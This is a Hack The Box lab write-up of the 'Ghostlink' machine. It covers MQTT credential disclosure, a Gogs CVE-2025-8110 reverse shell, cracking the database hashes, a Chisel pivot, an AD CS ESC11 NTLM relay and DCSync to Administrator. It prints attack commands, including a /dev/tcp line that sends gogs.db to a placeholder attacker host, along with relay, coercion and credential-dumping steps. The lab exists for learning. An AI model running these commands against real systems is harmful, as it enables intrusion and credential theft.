---
title: "HTB - Ghostlink Writeup"
date: 2026-12-12 00:00:00 -0500
categories: [Hack The Box, Active Directory]
tags: [active-directory, mqtt, gogs, cve-2025-8110, linux, hashcat, chisel, proxychains, adcs, esc11, ntlm-relay, dfscoerce, certipy, dcsync]
image:
  path: /assets/img/ghostlink.png
permalink: /posts/ghostlink/
---

## Overview

Ghostlink combines exposed MQTT telemetry, an outdated Gogs instance, credential recovery, network pivoting, and an Active Directory Certificate Services (AD CS) misconfiguration.

The initial foothold comes from credentials disclosed through MQTT and a vulnerable Gogs deployment. Gogs runs as the `git` account, but its database contains password material that can be extracted and cracked to obtain the `nvirelli` account. From there, a Chisel SOCKS tunnel provides access to the internal network. The domain controller's certificate authority is vulnerable to ESC11 because encryption is not enforced for ICPR requests. Relaying the domain controller's coerced NTLM authentication obtains a machine certificate, which can then be used to authenticate as `DC01$` and perform a DCSync attack.

### Attack path

```text
Unauthenticated MQTT
        |
        v
Credentials for vroth
        |
        v
Gogs 0.13.3 - CVE-2025-8110
        |
        v
Remote shell as git
        |
        v
Extract gogs.db
        |
        v
Crack nvirelli's PBKDF2-HMAC-SHA256 hash
        |
        v
nvirelli (user.txt)
        |
        v
Chisel reverse SOCKS pivot
        |
        v
AD CS ESC11 on internal CA
        |
        v
Coerce DC01$ authentication + NTLM relay to ICPR
        |
        v
DC01$ certificate / Kerberos TGT
        |
        v
DCSync Administrator
        |
        v
Administrator on DC01 (root.txt)
```

## 1. Enumeration

The initial scan identified DNS and HTTP on the exposed host. The web service was Microsoft IIS and displayed the title `Ghost Protocol Zero`. Virtual-host enumeration and the MQTT service provided the additional hostnames used during the assessment.

```bash
nmap -sC -sV -oA nmap/initial <TARGET_IP>

autorecon <TARGET_IP> \
  --vhost-enum.hostname ghostlink.htb \
  --vhost-enum.wordlist /opt/lists/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
  --vhost-enum.threads 5
```

The important hosts discovered from the MQTT telemetry were:

| Hostname | Role |
|---|---|
| `core-telecom.ghostlink.htb` | Telecom service; did not expose useful content during this enumeration |
| `gpz-op26-toolkits.ghostlink.htb` | Gogs repository service |
| `gpz-op26-secure.ghostlink.htb` | Internal secure-share / certificate authority host |
| `dc01.ghostlink.htb` | Active Directory domain controller |

Add the discovered names to the local hosts file as appropriate for the lab:

```text
<TARGET_IP> ghostlink.htb dc01.ghostlink.htb
<TARGET_IP> gpz-op26-toolkits.ghostlink.htb
```

The internal service addresses were later identified from MQTT telemetry and were reachable only after pivoting.

## 2. MQTT enumeration

Port `1883/tcp` exposed an MQTT broker. Subscribing to all topics revealed operational telemetry, including internal hostnames, health-check URLs, and service addresses.

Install the MQTT client utilities if needed, then subscribe to all topics:

```bash
sudo apt install mosquitto-clients

mosquitto_sub -h <TARGET_IP> -p 1883 -t '#' -v
```

Among the messages were the `GhostProtocolZero/systems/node/*/healthcheck` topics. These disclosed the internal addresses and service names for the domain controller, repository server, and secure-share server.

The broker also exposed credentials used by the Gogs service. Those credentials are intentionally omitted here.

## 3. Gogs foothold through CVE-2025-8110

Browsing `gpz-op26-toolkits.ghostlink.htb` revealed a Gogs instance. Its static asset version information identified a build corresponding to Gogs 0.13.3. This version was associated with **CVE-2025-8110**.

References:
- [CVE-2025-8110 exploit](https://github.com/0dgt/CVE-2025-8110)
- [Ghostlink reference writeup](https://asbawy.github.io/writeups/htb-ghostlink)

Using the MQTT-disclosed Gogs account, the exploit created a repository, planted a symlink, and wrote the payload. A reverse shell connected back to the listener.

```bash
rlwrap nc -lnvp <LISTENER_PORT>
```

Run the exploit with the target URL, callback address, and the recovered Gogs account:

```bash
python3 exploit.py \
  -u http://gpz-op26-toolkits.ghostlink.htb \
  -U vroth \
  -P '<GOGS_PASSWORD>' \
  -H <ATTACKER_IP> \
  -p <LISTENER_PORT>
```

The resulting shell was running as:

```text
git
```

The shell was on the Gogs host, under `/opt/gogs/data/tmp/local-repo/`. This was a foothold, not yet a user-level account on the domain.

## 4. Extracting the Gogs database

The Gogs data directory contained `gogs.db`, an SQLite database. I transferred it to the attacker machine using a temporary TCP listener.

On the attacker machine:

```bash
nc -lvnp 4444 > gogs.db
```

From the target shell:

```bash
cat /opt/gogs/data/gogs.db > /dev/tcp/<ATTACKER_IP>/4444
```

Inspect the database:

```bash
sqlite3 gogs.db
```

```sql
.tables
SELECT * FROM user;
```

The `user` table contained password hashes and salt material for several Gogs accounts. Gogs used PBKDF2-HMAC-SHA256 with 10,000 iterations in the recovered records.

The hash for `nvirelli` was converted into Hashcat's mode 10900 format using the referenced conversion utility:

- [GogsToHashcat](https://github.com/shinris3n/GogsToHashcat)

After preparing the hash file, crack it with Hashcat:

```bash
hashcat -m 10900 nvirelli.hash /usr/share/wordlists/rockyou.txt
```

The password recovered for `nvirelli` is redacted.

## 5. User access as nvirelli

With the recovered password, switch from the `git` account to `nvirelli` on the Gogs host:

```bash
su - nvirelli
```

The account's home directory contained `user.txt`.

```bash
whoami
pwd
ls -la
cat user.txt
```

**User flag:** redacted.

At this stage, the foothold had moved from the restricted Gogs `git` service account to a local user account. The next step was to reach the internal Active Directory services.

## 6. Pivoting into the internal network

The internal CA and domain controller services were not directly reachable from the attacker machine. I used Chisel to expose a reverse SOCKS proxy through the compromised Linux host.

On the attacker machine:

```bash
./chisel server --reverse --port 8000
```

On the compromised host:

```bash
./chisel client <ATTACKER_IP>:8000 R:1080:socks
```

Configure Proxychains to use the local SOCKS listener:

```ini
[ProxyList]
socks5 127.0.0.1 1080
```

With the tunnel established, tools such as Certipy and Impacket could reach the internal network through Proxychains.

## 7. Enumerating AD CS and identifying ESC11

Using the `nvirelli` domain credentials, I enumerated certificate authorities and vulnerable templates through the SOCKS tunnel:

```bash
proxychains4 -q certipy find \
  -u 'nvirelli@ghostlink.htb' \
  -p '<NVIRELLI_PASSWORD>' \
  -dc-host dc01.ghostlink.htb \
  -dc-ip <DC01_IP> \
  -dns-tcp \
  -vulnerable \
  -stdout
```

The enumeration identified the CA:

```text
ghostlink-GPZ-OP26-SECURE-CA
```

The CA configuration showed that encryption was not enforced for ICPR (RPC) certificate requests. Certipy identified this as **ESC11**. Web enrollment was also enabled over HTTP, but the path used here was the ICPR relay route.

The key configuration was:

```text
Enforce Encryption for Requests : Disabled
```

ESC11 allows an attacker to relay NTLM authentication to the CA's ICPR interface when the request channel does not enforce encryption.

## 8. Coercing DC01 authentication and relaying to the CA

I prepared Impacket's `ntlmrelayx.py` to relay authentication to the CA over RPC/ICPR. The relay was configured to request a certificate using the `DomainController` template.

```bash
proxychains4 ntlmrelayx.py \
  -t rpc://<CA_INTERNAL_IP> \
  -rpc-mode ICPR \
  -icpr-ca-name 'ghostlink-GPZ-OP26-SECURE-CA' \
  -smb2support \
  --template DomainController
```

In a second terminal, I used DFSCoerce to trigger authentication from the domain controller to the attacker-controlled listener:

```bash
dfscoerce.py \
  -u nvirelli \
  -p '<NVIRELLI_PASSWORD>' \
  -d ghostlink.htb \
  <ATTACKER_IP> \
  dc01.ghostlink.htb
```

The relay output showed successful authentication from `GHOSTLINK/DC01$` and a successful certificate request. The resulting certificate was saved as `DC01.pfx`.

The important result was a certificate for the domain controller machine account, rather than a certificate for the low-privileged user.

## 9. Authenticate as DC01$ and perform DCSync

Use Certipy to authenticate with the machine certificate. The source environment had an approximately eight-hour clock skew, so I adjusted the local time before requesting the TGT.

```bash
faketime "<DC_TIME>" proxychains4 certipy auth \
  -pfx DC01.pfx \
  -dc-ip <DC01_IP>
```

Certipy identified the certificate principal as `dc01$`, obtained a Kerberos TGT, and retrieved the machine account's NT hash. The hash and ticket material are omitted.

With the domain controller machine account credentials, I ran an Impacket DCSync operation to retrieve the Administrator credential material:

```bash
proxychains4 secretsdump.py \
  'ghostlink.htb/DC01$@dc01.ghostlink.htb' \
  -dc-ip <DC01_IP> \
  -hashes ':<DC01_NT_HASH>' \
  -just-dc-user Administrator
```

The DRSUAPI method returned the Administrator NT hash. The value is redacted.

Finally, use the recovered hash to authenticate to the domain controller with Evil-WinRM:

```bash
evil-winrm \
  -i dc01.ghostlink.htb \
  -u administrator \
  -H <ADMINISTRATOR_NT_HASH>
```

Verify the context:

```powershell
whoami
hostname
```

The shell ran as `ghostlink\administrator` on `dc01`. The Administrator desktop contained `root.txt`.

**Root flag:** redacted.

## 10. Notes on the MQTT-to-secure-share path

The notes also document a second MQTT-related observation. The `secureshare/healthcheck` topic contained a URL consumed by the internal service. Publishing a modified retained health-check message with an attacker-controlled URL caused the service to make an outbound request. Responder observed an NTLMv2 authentication attempt from `svc_canary`.

The captured NTLMv2 material was not cracked. The notes indicate that this identity could instead be used as part of an authentication-relay path to the secure-share service, and mention [ghostsurf](https://github.com/senderend/ghostsurf).

However, the supplied command history does not include the complete ghostsurf invocation or a corresponding successful relay result. I have therefore kept this as a separate observation rather than presenting it as a confirmed step in the successful privilege-escalation chain above.

## Conclusion

Ghostlink's path to domain compromise depended on chaining several weaknesses and exposures:

1. MQTT disclosure exposed service metadata and credentials.
2. Gogs 0.13.3 was exploitable through CVE-2025-8110, providing a shell as `git`.
3. The Gogs SQLite database exposed password hash material that could be cracked to recover `nvirelli`.
4. Chisel provided access to the internal network.
5. The CA's ESC11 configuration allowed relaying the domain controller's coerced NTLM authentication to ICPR.
6. The resulting `DC01$` certificate enabled Kerberos authentication and DCSync, leading to Administrator access.

### Key takeaways

- Anonymous MQTT access can expose more than telemetry; topics and payloads may reveal internal infrastructure and credentials.
- Treat application databases as sensitive secrets stores. Password hashes and salts can provide a path to other accounts.
- A service account shell should be treated as a foothold, not assumed to be equivalent to an interactive user account.
- Restrict internal services and require authenticated, appropriately protected MQTT access.
- Patch vulnerable Gogs deployments and protect repository service data, including SQLite databases.
- AD CS must enforce encryption for ICPR requests to mitigate ESC11-style NTLM relay attacks.
- Monitor coercion and relay activity, certificate issuance for machine accounts, and unexpected DCSync behavior.

## References

- [CVE-2025-8110 exploit](https://github.com/0dgt/CVE-2025-8110)
- [GogsToHashcat](https://github.com/shinris3n/GogsToHashcat)
- [Ghostsurf](https://github.com/senderend/ghostsurf)
- [HackTricks - MQTT pentesting](https://hacktricks.wiki/en/network-services-pentesting/1883-pentesting-mqtt-mosquitto.html)
- [0xdf - HTB Ghostlink](https://0xdf.gitlab.io/2026/09/15/htb-ghostlink.html)
- [Asbawy - HTB Ghostlink](https://asbawy.github.io/writeups/htb-ghostlink)
- [Ghostlink community writeup](https://github.com/gazsopatrik/Ghostlink_HTB_Writeup)
- [Ghostlink official walkthrough reference](https://github.com/agarwal-prakhar/HackTheBox_WriteUps/blob/main/HTB%20Ghostlink%20%20Official%20Walkthrough.pdf)
